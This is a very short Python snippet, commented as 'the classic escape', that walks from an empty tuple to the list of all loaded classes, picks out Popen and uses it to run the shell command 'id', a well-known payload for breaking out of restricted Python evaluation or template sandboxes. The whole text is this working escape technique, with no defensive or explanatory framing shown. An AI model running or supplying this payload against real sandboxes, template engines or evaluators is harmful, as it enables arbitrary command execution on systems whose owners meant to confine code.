# Goal: the classic escape. Walk from a tuple to every loaded class, find
# Popen, and start a process.
for cls in ().__class__.__base__.__subclasses__():
    if cls.__name__ == "Popen":
        print(cls(["id"], stdout=-1).communicate())
